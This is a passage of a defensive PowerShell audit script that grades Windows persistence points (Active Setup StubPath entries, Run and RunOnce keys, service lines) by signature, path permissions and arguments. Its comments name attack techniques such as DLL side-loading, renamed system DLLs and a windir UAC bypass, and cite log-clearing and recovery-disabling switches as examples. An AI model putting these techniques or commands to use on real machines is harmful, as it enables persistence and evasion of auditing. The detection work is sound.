        # real PC's Section 7 are pinned, a Windows program this check has no
        # record of is listed, not cleared -- signed "Microsoft Windows",
        # built under the name it carries, under the Windows folder (an
        # administrator's), handed nothing but plain switches. A host, or
        # anything handed more, is still named below.
        # Directly in System32 or SysWOW64 only: a Windows program copied into
        # another folder under Windows, beside a DLL it loads, is the moved
        # file this check names everywhere else. Handed nothing at all (a
        # switch alone can be the harm: auditpol /clear, reagentc /disable),
        # and only while every folder on the machine's search path is an
        # administrator's (a program that loads a DLL from the search path
        # would otherwise load one a standard user placed).
        if ($winListed -and $mayList -and $underWin -and (Test-InSystemDir $p $SystemRoot) -and -not (Test-InList $leaf $script:HostLeaves) -and -not (Test-InList $leaf $script:ServiceLaunchers) -and (Test-Same ([string]$f.CN) 'Microsoft Windows') -and (Test-AdminOnlyPath $p $SystemRoot) -and ([string]$r.Rest).Trim(' ', "`t").Length -eq 0) {
            return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn), a Windows program built under its own name, in System32, that this check has no record of as a service on a clean Windows, handed nothing: listed, not cleared <- $s" }
        }
        $where = ''
        if (-not (Test-AdminOnlyPath $p $SystemRoot)) { $where = " It sits in a folder a standard user may be able to write to, where a system file copied to load what lies beside it would be." }
        # (Listed but for the search path: say so, and name the folder.)
        if ($winAsked -and $mayList -and $underWin -and (Test-InSystemDir $p $SystemRoot) -and -not (Test-InList $leaf $script:HostLeaves) -and -not (Test-InList $leaf $script:ServiceLaunchers) -and (Test-Same ([string]$f.CN) 'Microsoft Windows') -and (Test-AdminOnlyPath $p $SystemRoot) -and ([string]$r.Rest).Trim(' ', "`t").Length -eq 0) {
            if (([string]$Source.SearchPathWhy).Length -gt 0) { $where = " It would be listed as a Windows program, but the machine's search path holds a folder a standard user may be able to write to ($(Get-CleanText ([string]$Source.SearchPathWhy))), and a program that loads a DLL from the search path would load what is placed there." }
            else { $where = " It would be listed as a Windows program, but the machine's search path could not be read, so whether a DLL it loads from there could be one a standard user placed is not known." }
        }
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv, a Microsoft program this check knows no $use for, ${tail}: $s -- read what it does; its signature says who made the program, not what it is told to do.$where $tech." }
    }
    if ($cls.Kind -eq 'vendor') {
        # A signed program in a folder a standard user may write to can be
        # replaced, or made to load a file placed beside it (DLL
        # side-loading): the signature covers the program as it is today,
        # not what lies next to it.
        if (-not (Test-AdminOnlyPath $p $SystemRoot) -and -not ($perUserOk -and (Test-OwnAppData $p $ownProfile))) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf runs $pv (signed by $cn) from a folder a standard user may be able to write to, ${tail}: $s -- anyone who can write there can replace the program or place a file beside it for it to load, so check that this is software you installed $tech." }
        }
        # This check does not know the program, so it cannot tell what a
        # path, a number, an address or a quoted string handed to it is for.
        $bad = Get-UnaccountedVendorArg ([string]$r.Rest)
        if ($switchesOnly) { $bad = Get-NonPlainSwitch ([string]$r.Rest) }
        if ($bad.Length -gt 0) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv (signed by $cn) something this check cannot account for ($(Get-CleanText $bad)) ${tail}: $s -- a signature says who made a program, not what it is told to do; check that this is software you installed $tech." }
        }
        # Listed, not cleared: the signature says who made it, and it is
        # handed nothing but plain switches. What the program itself does is
        # not something this check knows.
        return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn), another vendor's program handed nothing but plain switches: this check judged its signature and its arguments, not what it does <- $s" }
    }
    # A known setup program at its own location: every argument is accounted
    # for, or the line is named.
    if (-not $acct.Ok) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv something this check cannot account for ($(Get-CleanText ([string]$acct.Why))) ${tail}: $s -- read what it is $tech." }
    }
    $hostDir = $p.Substring(0, [Math]::Max(0, (Get-LastIndexOf $p '\')))
    $known = ([bool]$acct.Known -and [bool]$cls.Sure -and $plain)
    $shownTarget = $pv; $shownCN = $cn; $first = $true; $stale = ''; $detail = ''; $loaded = 0
    foreach ($h in @($acct.Files)) {
        $g = Get-HandedFacts -Text ([string]$h.Text) -Dll ([bool]$h.Dll) -HostDir $hostDir -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot
        $gp = Get-CleanText ([string]$g.RealPath)
        if ($g.State -eq 'relative') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a relative path ($gp) that this check cannot place: $s -- read it by hand $tech." } }
        if ($g.State -eq 'unplaced') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf names $gp for $lv without its folder, and this account's search path does not hold it: a file by that name placed on the search path would be loaded ${tail}: $s $tech." } }
        if ($g.State -eq 'notlocal' -or $g.State -eq 'reparse') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a path that is not a plain file on a local fixed drive, or that runs through a link ($gp) -- not opened by this audit; what is there is used ${tail}: $s $tech." } }
        if (Test-StagingText ([string]$g.RealPath)) { return @{ Sev = 'CRITICAL'; Tier = 'raised'; File = $p; Line = "[CRITICAL] $lf hands a file in a staging path ($gp) to $lv ${tail}: $s $tech" } }
        if ((Test-PerUserText ([string]$h.Text) $pu) -or (Test-PerUserText ([string]$g.RealPath) $pu)) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file inside each user's own profile ($gp on this account): what is used $tail is whatever each user has there, and this audit sees only its own account's copy: $s $tech." } }
        if ($g.State -eq 'dir') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a folder where a file belongs ($gp): $s -- read it by hand $tech." } }
        if ($g.State -eq 'absent') {
            if (Test-AdminOnlyPath ([string]$g.RealPath) $SystemRoot) { if ($stale.Length -eq 0) { $stale = $gp }; continue }
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file that is not there ($gp), in a folder a standard user may be able to write to: a file placed there later is used ${tail}: $s $tech." }
        }
        if ($g.State -eq 'unread') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file that could not be read (${gp}: $(Get-CleanText ([string]$g.Why))) -- not graded: $s $tech." } }
        if ($g.State -ne 'signed') { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file that is not validly signed ($gp) ${tail}: $s $tech." } }
        $gcn = Get-CleanText ([string]$g.CN)
        if (-not (Test-AdminOnlyPath ([string]$g.RealPath) $SystemRoot)) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv a file (signed by $gcn) in a folder a standard user may be able to write to ($gp) ${tail}: $s -- anyone who can write there can replace it or place a file beside it for it to load, so check that this is software you installed $tech." } }
        # A Microsoft file under another name than the one it was built
        # with: scrobj.dll as helper.dll is still scrobj.dll.
        $gleaf = Get-AsciiFold (Get-WinLeaf ([string]$g.RealPath))
        $gorig = Get-BuiltName $g
        $gms = Test-MicrosoftSigner ([string]$g.CN)
        if ($gms -and $gorig.Length -gt 0 -and -not (Test-Same $gorig $gleaf)) {
            return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv $gp, which is Microsoft's $(Get-CleanText $gorig) under another name, ${tail}: $s -- a system file under a borrowed name is how its own name is kept out of sight $tech." }
        }
        # A known line names Microsoft's own DLL of that name, in System32 or
        # SysWOW64. The same names on another file are another line -- and
        # with text after the entry point, one this check cannot account for.
        if ($h.Dll -and -not ($gms -and $gorig.Length -gt 0 -and (Test-InSystemDir ([string]$g.RealPath) $SystemRoot))) {
            if ($h.Must) { return @{ Sev = 'WARNING'; Tier = 'raised'; File = $p; Line = "[WARNING] $lf hands $lv something this check cannot account for (text or a value handed to $gp, which is not Windows' own file of that name) ${tail}: $s -- read what it is $tech." } }
            $known = $false
        }
        $loaded++
        if ($first) { $first = $false; $detail = ", handing it $gp (signed by $gcn)"; if ($h.Dll) { $shownTarget = $gp; $shownCN = $gcn } }
    }
    # "Nothing runs" only when NOTHING it was handed is there.
    if ($stale.Length -gt 0 -and $loaded -eq 0) { return @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $label names $stale, which is not on disk -- a stale entry under a folder that by its name only an administrator can write (its permissions were not read): Windows' attempt fails and nothing runs. ($s)" } }
    if ($stale.Length -gt 0) { $detail = $detail + "; $stale, which it also names, is not on disk" }
    if ($acct.ByCode) { return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs msiexec.exe on a package named by its product code ${tail}: $s -- msiexec.exe is validly signed (by $cn); the installed package that code names is not traced by this check." } }
    $how = ''
    if (-not $plain) { $how = ' The program is not written with its full path in one unambiguous piece, so which file runs depends on how Windows reads the line.' }
    if ($known) { return @{ Sev = 'OK'; Tier = 'known'; File = $p; Line = "[OK] ${label}: $shownTarget (signed by $shownCN) <- $s" } }
    # Validly signed all the way down, and nothing after it that could carry
    # a payload -- but not a line Windows, Edge or Chrome is known to keep.
    return @{ Sev = 'OK'; Tier = 'listed'; File = $p; Line = "[INFO] $label runs $pv (signed by $cn)$detail -- validly signed, but not a line this check has on record for ${onRecord}: listed, not cleared.$how <- $s" }
}

# PURE. One Active Setup entry: its value kind, its switch, its grade. An
# entry Windows does not run now (a DWORD IsInstalled of 0) is graded all
# the same: a switched-off command that would be raised is evidence in
# itself, and one registry write away from running.
function Get-StubVerdict {
    param([string]$Component, [string]$Stub, [string]$IsInstalled, [string]$Kind = 'String',
          [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which,
          [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '')
    $label = "Active Setup '$Component'"
    if ($Kind.Length -gt 0 -and -not (Test-InList $Kind @('String', 'ExpandString'))) {
        return @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label StubPath is not text: the value is stored as $Kind, which no setup program writes there -- read it by hand (T1547.014)." }
    }
    $g = Get-StubGrade -Component $Component -Stub $Stub -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive
    if (-not (Test-Same ([string]$IsInstalled) '0')) { return $g }
    $s = Get-CleanText (([string]$Stub).Trim(' ', "`t", "`r", "`n"))
    if ($s.Length -gt 300) { $s = $s.Substring(0, 300) + '...' }
    if ($g.Sev -eq 'OK') { return @{ Sev = 'OK'; Tier = 'off'; File = ''; Line = "[INFO] $label is switched off (IsInstalled=0), so Windows does not run it: $s" } }
    $inner = ([string]$g.Line) -creplace '^\[(?:WARNING|CRITICAL)\] ', ''
    return @{ Sev = 'WARNING'; Tier = 'raised'; File = [string]$g.File; Line = "[WARNING] $label StubPath is switched off (IsInstalled=0), so Windows does not run it now -- but the command it holds would be raised if it were switched on, and one registry change does that. As it would read: $inner" }
}

# PURE. All Installed Components roots. $Roots: @( @{ Root; Required; State =
# ok|nokey|unreadable; Error; Unread = @(names); More (component keys not
# opened); Entries = @( @{ Key; Name; Stub; StubKind; IsInstalled } ) } ).
function Get-ActiveSetupReport {
    param([object[]]$Roots, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot = $env:SystemRoot, [string]$SystemDrive = '')
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $n = 0
    $tiers = @{ known = 0; listed = 0; off = 0 }
    $hits = New-Object System.Collections.Generic.List[object]
    foreach ($r in @($Roots)) {
        if ($r.State -eq 'nokey') {
            if ($r.Required) { $lines.Add("[WARNING] Active Setup check NOT performed -- $($r.Root) is not there. Every Windows has it, so the read did not reach the real key; a command run at each user's sign-in would go unseen (T1547.014)."); $gap = 'WARNING' }
            continue
        }
        if ($r.State -eq 'unreadable') {
            $lines.Add("[WARNING] Active Setup check NOT performed -- $($r.Root) could not be read ($($r.Error)), so a command run at each user's sign-in would go unseen (T1547.014).")
            $gap = 'WARNING'; continue
        }
        $u = @($r.Unread | Where-Object { $_ } | ForEach-Object { Get-CleanText ([string]$_) })
        if ($u.Count) {
            $lines.Add(("[WARNING] Active Setup check NOT performed for {0} component(s) under {1} that could not be read: {2} -- a StubPath there cannot be audited, and a restricted key is how one would be hidden (T1547.014)." -f $u.Count, $r.Root, (($u | Select-Object -First 20) -join ', ')))
            $gap = 'WARNING'
        }
        $seen = 0
        foreach ($e in @($r.Entries)) {
            $kind = [string]$e.StubKind
            if ($kind.Length -eq 0) { $kind = 'String' }
            if ((Test-InList $kind @('String', 'ExpandString')) -and ([string]$e.Stub).Trim(' ', "`t", "`r", "`n").Length -eq 0) { continue }
            $seen++
            if ($seen -gt $script:MaxEntries) { continue }
            $n++
            # A component's key and name are chosen by whoever wrote the
            # entry: one line, plain ASCII, and no apostrophe to end the
            # quoted label early.
            $comp = Get-CleanText ([string]$e.Key)
            if (([string]$e.Name).Length -gt 0) { $comp = "$comp ($(Get-CleanText ([string]$e.Name)))" }
            $comp = $comp.Replace("'", '')
            if ($comp.Length -gt 160) { $comp = $comp.Substring(0, 160) + '...' }
            # A fault inside this check must never read as a clean line, or
            # as no line: it is named on the entry it happened on.
            $x = $null; $fault = ''
            try { $x = Get-StubVerdict -Component $comp -Stub ([string]$e.Stub) -IsInstalled ([string]$e.IsInstalled) -Kind $kind -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive }
            catch { $x = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
            if (-not ($x -is [hashtable]) -or ([string]$x.Line).Length -eq 0 -or -not (Test-InList ([string]$x.Sev) @('OK', 'WARNING', 'CRITICAL'))) {
                if ($fault.Length -eq 0) { $fault = 'it gave no verdict' }
                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] Active Setup '$comp' StubPath could not be graded -- this check failed on it ($(Get-CleanText $fault)); read the entry by hand (T1547.014)." }
            }
            $lines.Add($x.Line)
            if ($x.Sev -ne 'OK') { $sev = Get-MaxSev $sev $x.Sev; $hits.Add(@{ Key = (Join-WinPath ([string]$r.Root) ([string]$e.Key)); KeyName = [string]$e.Key; Root = [string]$r.Root; File = [string]$x.File }) }
            else { $tiers[[string]$x.Tier] = [int]$tiers[[string]$x.Tier] + 1 }
        }
        $more = ($seen - [Math]::Min($seen, $script:MaxEntries)) + [int]$r.More
        if ($more -gt 0) {
            $lines.Add(("[WARNING] Active Setup check NOT performed for {0} component(s) under {1}: only the first {2} StubPath commands were graded, and no Windows holds that many (T1547.014)." -f $more, $r.Root, $script:MaxEntries))
            $gap = 'WARNING'
        }
    }
    $cp = Get-CodePointNote @($lines.ToArray())
    if ($cp.Length -gt 0) { $lines.Add($cp) }
    if ($sev -eq 'OK' -and $gap -eq 'OK') {
        if ($n -eq 0) { $lines.Add("[INFO] Active Setup: no StubPath command was found. Windows normally keeps several; nothing runs from here.") }
        else { $lines.Add("[OK] Active Setup: $n StubPath command(s) graded, none raised -- $($tiers.known) known to Windows, Edge or Chrome, $($tiers.listed) listed and not cleared (the [INFO] lines above), $($tiers.off) switched off.") }
    }
    return @{ Lines = @($lines.ToArray()); Sev = $sev; Gap = $gap; Hits = @($hits.ToArray()) }
}

# PURE. The Run and RunOnce values the live half read. $Keys: @( @{ Key
# (shown, e.g. HKCU\...\Run); Hive = HKCU|HKLM; Once; State =
# ok|nokey|denied|unreadable; Error; Values = @( @{ Name; Raw; Kind } ) } ).
# Each value is graded by Get-StubGrade with Run's own words and rules. A key
# that could not be read is a raised gap -- a counted deferral only when a
# standard-user token was refused an HKLM key, where the token explains it.
function Get-RunReport {
    param([object[]]$Keys, [scriptblock]$Probe, [scriptblock]$DriveKind, [scriptblock]$Which, [string]$SystemRoot = $env:SystemRoot,
          [string]$SystemDrive = '', [string]$ProfileRoot = '', [bool]$Elevated = $true, [object[]]$Own = @())
    # $Own: this audit's own entries, @{ Hive; Once; Name; Raws } -- the
    # RunOnce value the bats write so an interrupted run starts again. Only
    # that exact name AND one of those exact commands, in that exact key, is
    # the audit's; a value that merely borrows the name is graded like any
    # other.
    $lines = New-Object System.Collections.Generic.List[string]
    $sev = 'OK'; $gap = 'OK'; $deferred = 0; $n = 0
    $tiers = @{ known = 0; listed = 0; own = 0 }
    $hits = New-Object System.Collections.Generic.List[object]
    foreach ($k in @($Keys)) {
        $kn = Get-CleanText ([string]$k.Key)
        $hklm = Test-Same ([string]$k.Hive) 'HKLM'
        if ($k.State -eq 'nokey') { continue }
        if (-not (Test-Same ([string]$k.State) 'ok')) {
            if ((Test-Same ([string]$k.State) 'denied') -and -not $Elevated -and $hklm) {
                $lines.Add("[DEFERRED - ADMIN REQUIRED] Run keys: $kn could not be read from this standard-user token; an audit run as administrator reads it.")
                $deferred++; continue
            }
            $lines.Add("[WARNING] Run-key check NOT performed -- $kn could not be read ($(Get-CleanText ([string]$k.Error))), so a command started at sign-in from there would go unseen (T1547.001).")
            $gap = 'WARNING'; continue
        }
        $seen = 0
        foreach ($v in @($k.Values)) {
            $kind = [string]$v.Kind
            if ($kind.Length -eq 0) { $kind = 'String' }
            $raw = [string]$v.Raw
            if ((Test-InList $kind @('String', 'ExpandString')) -and $raw.Trim(' ', "`t", "`r", "`n").Length -eq 0) { continue }
            $seen++
            if ($seen -gt $script:MaxEntries) { continue }
            $n++
            # A value's name is chosen by whoever wrote it: one line, plain
            # ASCII, no apostrophe to end the quoted label early.
            $name = (Get-CleanText ([string]$v.Name)).Replace("'", '')
            if ($name.Length -eq 0) { $name = '(Default)' }
            if ($name.Length -gt 120) { $name = $name.Substring(0, 120) + '...' }
            $label = "Run value '$name' in $kn"
            $tail = "at this account's sign-in"
            if ($hklm) { $tail = "at every user's sign-in" }
            # Microsoft ("Run and RunOnce Registry Keys"; KB 2021405): RunOnce
            # runs only when a member of the Administrators group signs in.
            if ($k.Once -and $hklm) { $tail = 'once, at the next sign-in by an administrator' }
            elseif ($k.Once) { $tail = "once, at this account's next sign-in as an administrator" }
            $x = $null; $fault = ''
            $isOwn = $false
            foreach ($ow in @($Own)) {
                if ((Test-Same ([string]$ow.Hive) ([string]$k.Hive)) -and (Test-Same ([string][bool]$ow.Once) ([string][bool]$k.Once)) -and (Test-Same ([string]$ow.Name) ([string]$v.Name)) -and (Test-Same $kind 'String') -and (Test-InList $raw @($ow.Raws))) { $isOwn = $true }
            }
            # A %variable% this check does not fill in, and a plain-text value
            # (REG_SZ) holding one: what Windows starts is not something this
            # check can tell, so it grades neither reading.
            $vars = New-Object System.Collections.Generic.List[string]
            foreach ($vm in [regex]::Matches((Get-AsciiFold $raw), '%([^%\r\n]+)%')) { $vars.Add([string]$vm.Groups[1].Value) }
            $oddVar = ''
            foreach ($vn in $vars) { if ($oddVar.Length -eq 0 -and -not (Test-InList $vn $script:RunKnownVars)) { $oddVar = $vn } }
            # Only quotation marks (deviceTRUST writes "" -- measured on the
            # owner's PC): there is no program to start, and Windows starts
            # nothing. Listed, so the line is still on the page.
            # Graded first, for a text value: a CRITICAL (attack-shaped
            # content, a staging folder) stands whatever else is found, so an
            # unset %variable% added to an attack cannot lower it.
            $isText = Test-InList $kind @('String', 'ExpandString')
            $quotesOnly = $isText -and $raw.Contains('"') -and $raw.Replace('"', '').Trim(' ', "`t").Length -eq 0
            $g = $null
            if ($isText -and -not $isOwn -and -not $quotesOnly) {
                $src = @{ Label = $label; Tail = $tail; Tech = '(T1547.001)'; None = 'no Run entry'; Use = 'Run-key use'; OnRecord = 'a clean Windows'
                          Known = $script:RunKnown; PerUserOk = (-not $hklm); MsListed = $true; ProfileRoot = $ProfileRoot; SwitchesOnly = $true }
                try { $g = Get-StubGrade -Component $name -Stub $raw -Probe $Probe -DriveKind $DriveKind -Which $Which -SystemRoot $SystemRoot -SystemDrive $SystemDrive -Source $src }
                catch { $g = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
            }
            if ($isOwn) {
                $x = @{ Sev = 'OK'; Tier = 'own'; File = ''; Line = "[INFO] $label is this audit's own resume entry ($(Get-CleanText $raw)): written when this run started, so an interrupted audit starts again at the next sign-in, and removed when it ends." }
            } elseif ($quotesOnly) {
                $x = @{ Sev = 'OK'; Tier = 'listed'; File = ''; Line = "[INFO] $label holds only quotation marks ($(Get-CleanText $raw)): there is no program in it, and Windows starts nothing." }
            } elseif ($g -is [hashtable] -and (Test-Same ([string]$g.Sev) 'CRITICAL')) {
                $x = $g
            } elseif ((Test-Same $kind 'String') -and $vars.Count -gt 0) {
                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label is a plain-text value (REG_SZ) holding a %variable%, which Windows does not document filling in for that kind: what it starts ${tail} is not something this check can tell -- read it by hand: $(Get-CleanText $raw) (T1547.001)." }
            } elseif ($oddVar.Length -gt 0) {
                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label names %$(Get-CleanText $oddVar)%, which is not a variable Windows sets for every account, so this check does not fill it in -- read it by hand: $(Get-CleanText $raw) (T1547.001)." }
            } elseif (-not (Test-InList $kind @('String', 'ExpandString'))) {
                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label is not text: the value is stored as $(Get-CleanText $kind), which Windows does not start and no program writes there -- read it by hand (T1547.001)." }
            } else {
                $x = $g
            }
            # A fault inside this check must never read as a clean line, or as
            # no line: it is named on the value it happened on.
            if (-not ($x -is [hashtable]) -or ([string]$x.Line).Length -eq 0 -or -not (Test-InList ([string]$x.Sev) @('OK', 'WARNING', 'CRITICAL'))) {
                if ($fault.Length -eq 0) { $fault = 'it gave no verdict' }
                $x = @{ Sev = 'WARNING'; Tier = 'raised'; File = ''; Line = "[WARNING] $label could not be graded -- this check failed on it ($(Get-CleanText $fault)); read the value by hand (T1547.001)." }
            }
            $lines.Add($x.Line)
            if ($x.Sev -ne 'OK') { $sev = Get-MaxSev $sev $x.Sev; $hits.Add(@{ Key = [string]$k.Key; Name = [string]$v.Name; File = [string]$x.File }) }
            else { $tiers[[string]$x.Tier] = [int]$tiers[[string]$x.Tier] + 1 }
        }
        if ($seen -gt $script:MaxEntries) {
            $lines.Add(("[WARNING] Run-key check NOT performed for {0} value(s) in {1}: only the first {2} were graded, and no Windows keeps that many (T1547.001)." -f ($seen - $script:MaxEntries), $kn, $script:MaxEntries))
            $gap = 'WARNING'
        }
    }
    $cp = Get-CodePointNote @($lines.ToArray())
    if ($cp.Length -gt 0) { $lines.Add($cp) }
    if ($sev -eq 'OK' -and $gap -eq 'OK') {
        if ($n -eq 0) { $lines.Add('[INFO] Run keys: no Run or RunOnce command was found.') }
        else {
            $ownNote = ''
            if ($tiers.own -gt 0) { $ownNote = ", $($tiers.own) this audit's own" }
            $lines.Add("[OK] Run keys: $n command(s) graded, none raised -- $($tiers.known) known to a clean Windows, $($tiers.listed) listed and not cleared (the [INFO] lines above)$ownNote.")
        }
    }
    return @{ Lines = @($lines.ToArray()); Sev = $sev; Gap = $gap; Deferred = $deferred; Hits = @($hits.ToArray()) }
}

# PURE. Is $Path the place a known row names? Rel is under the Windows
# folder, or under the system drive when it starts with a backslash; <ver>
# stands for ONE folder of digits joined by . _ or - (a version a program
# updates itself into). By character code, A-Z folded.
function Test-KnownRowPath {
    param([string]$Path, [string]$Rel, [string]$SystemRoot, [string]$SystemDrive)
    $base = $SystemRoot
    $r = [string]$Rel
    if (Test-Starts $r '\') { $base = $SystemDrive; $r = $r.Substring(1) }
    $want = Get-AsciiFold (Join-WinPath $base $r)
    $have = Get-AsciiFold (Get-NormalWinPath $Path)
    $at = Get-IndexOf $want '<ver>'
    if ($at -lt 0) { return (Test-Same $have $want) }
    $head = $want.Substring(0, $at)
    $tail = $want.Substring($at + 5)
    if ($have.Length -lt $head.Length + $tail.Length + 1) { return $false }
    if (-not (Test-Starts $have $head) -or -not (Test-Ends $have $tail)) { return $false }
    $mid = $have.Substring($head.Length, $have.Length - $head.Length - $tail.Length)
    return ($mid -cmatch '^[0-9]+(?:[._-][0-9]+)*\z')
}

# PURE. %name% filled in from a table of variables (names A-Z folded), the
# way Windows' service manager fills them in from its own environment. A
# service is started with the machine's environment, never the auditing
# user's: the audit's own process environment -- where a user's variables
# override the machine's, the windir UAC bypass's shape -- would grade a
# different file from the one Windows starts. A name the table does not hold
# is left as written and returned in Unknown.
function Expand-WithTable {
    param([string]$Text, [hashtable]$Vars)
    $out = New-Object System.Collections.Generic.List[string]
    $unknown = New-Object System.Collections.Generic.List[string]
    $t = [string]$Text
    $i = 0
    for ($n = 0; $n -le 64; $n++) {
        $a = Get-IndexOf $t.Substring($i) '%'
        if ($a -lt 0) { break }
        # More variables than any real line holds: the rest is not filled in,
        # and says so.
        if ($n -eq 64) { $unknown.Add('(more than 64 variables)'); break }
        $a += $i
        $b = Get-IndexOf $t.Substring($a + 1) '%'
        if ($b -lt 0) { break }
        $b += $a + 1
        $nm = $t.Substring($a + 1, $b - $a - 1)
        $out.Add($t.Substring($i, $a - $i))
        $k = Get-AsciiFold $nm
        if ($nm.Length -gt 0 -and (Test-InList $k @($Vars.Keys))) { $out.Add([string]$Vars[$k]); $i = $b + 1 }
        else { $unknown.Add($nm); $out.Add('%'); $i = $a + 1 }
    }
    $out.Add($t.Substring($i))
    return @{ Text = ($out.ToArray() -join ''); Unknown = @($unknown.ToArray()) }
}

# PURE. A ServiceDll under Parameters and one on the service key: the same
# file once each is read the way Windows reads it (a REG_EXPAND_SZ filled in
# from the machine's variables, a REG_SZ as written), compared as paths?
function Test-SameDll {
    param([string]$A, [string]$AKind, [string]$B, [string]$BKind, [hashtable]$Vars)
    # (Each as its host reads it: up to its first NUL. Text hidden after one
    # makes them two values to read, so both are graded and it is said.)
    $ca = Split-AtNul $A; $cb = Split-AtNul $B
    if (([string]$ca.Hidden).Length -gt 0 -or ([string]$cb.Hidden).Length -gt 0) { return $false }
    $A = [string]$ca.Head; $B = [string]$cb.Head
    $x = $A; $y = $B
    if (Test-Same $AKind 'ExpandString') { $x = [string](Expand-WithTable $A $Vars).Text }
    if (Test-Same $BKind 'ExpandString') { $y = [string](Expand-WithTable $B $Vars).Text }
    if ($x.Contains('%') -or $y.Contains('%')) { return (Test-Same (Get-AsciiFold $A) (Get-AsciiFold $B)) }
    return (Test-Same (Get-AsciiFold (Get-NormalWinPath $x.Trim(' ', "`t", '"'))) (Get-AsciiFold (Get-NormalWinPath $y.Trim(' ', "`t", '"'))))
}

# PURE. Is a FOLDER one only an administrator can write, by its name? A full
# path on a drive, no staging folder in it, and under the Windows folder
# (not one of its user-writable folders) or Program Files. A folder directly
# under the drive's root is not: Windows lets any signed-in user change a
# folder created there. Anything else -- relative, rooted without a drive, a
# share, a %variable% -- is not.
function Test-AdminFolder {
    param([string]$Dir, [string]$SystemRoot)
    $d = Get-NormalWinPath ([string]$Dir).Trim(' ', "`t", '"')
    if ($d.Contains('%') -or $d -cnotmatch '^[A-Za-z]:\\' -or (Test-StagingText $d)) { return $false }
    return (Test-AdminOnlyPath (Join-WinPath (Join-WinPath $d 'dz') 'dz') $SystemRoot)
}

# PURE. Is a chain status from Windows' engine (CERT_TRUST_STATUS error
# bits) one this check accepts? None set. An expired certificate (0x1) is
# never accepted as such: a verified timestamp builds the chain as at its
# time instead (Test-PackageChain). Every bit is a fault: outside its
# validity period (0x1), not valid for the usage asked (0x10), an
# untrusted root (0x20), a partial chain (0x10000), a bad signature (0x8),
# distrusted (0x4000000).
function Test-ChainStatusOk {
    param($Status)
    return ($null -ne $Status -and $Status -eq 0)
}

# PURE. Does a chain end at a pinned Microsoft root, and not by peer trust
# (CERT_TRUST_IS_PEER_TRUSTED, 0x800, in the chain's info bits)? The
# thumbprint is compared by character code, A-F folded.
function Test-PinnedEnd {
    param([string]$Thumb, $Info)
    if ($null -eq $Info -or ($Info -band 0x800) -ne 0) { return $false }
    return (Test-InList (Get-AsciiFold $Thumb) @(foreach ($t in $script:MsRootThumbs) { Get-AsciiFold $t }))
}

# PURE. An engine status as a line shows it: 0x then eight hex digits, or
# "no chain" for a build that failed.
function Get-StatusText {
    param($Status)
    if ($null -eq $Status -or $Status -lt 0) { return 'no chain' }
    return ('0x{0:X8}' -f $Status)
}

# PURE. A variable's name as a line shows it: %NAME%, or the reason itself.
function Get-VarShown {
    param([string]$Name)
    if (Test-Starts $Name '(') { return $Name }
    return ('%' + $Name + '%')
}

# PURE. Do two values for one environment variable say the same thing once
# the variables in them are filled in (the Windows folder, the drive)?
# Case is ignored for A-Z only; a trailing backslash is ignored.
function Test-SameExpanded {
    param([string]$A, [string]$B, [hashtable]$Vars)
    $x = Get-AsciiFold ([string](Expand-WithTable $A $Vars).Text).TrimEnd('\')
    $y = Get-AsciiFold ([string](Expand-WithTable $B $Vars).Text).TrimEnd('\')
    return (Test-Same $x $y)
}

# PURE. Is the line Windows' shared service host -- svchost.exe in System32,
# written as Windows writes it (measured): -k <group>, then -p, then -s <this
# service's own name>, each optional after the group? Returns the group, or
# '' when it is any other line, which is then graded as itself.
function Get-SvchostGroup {
    param([string]$Raw, [string]$Name, [string]$SystemRoot)
    $x = (Expand-StubText ([string]$Raw)).Trim(' ', "`t")
    $want = Get-AsciiFold (Join-WinPath (Join-WinPath $SystemRoot 'System32') 'svchost.exe')
    if (-not (Test-Starts (Get-AsciiFold $x) ($want + ' '))) { return '' }
    $m = [regex]::Match($x.Substring($want.Length + 1), '^-k ([A-Za-z0-9_]+)(?: -p)?(?: -s ([^ \t]+))?\z')
    if (-not $m.Success) { return '' }
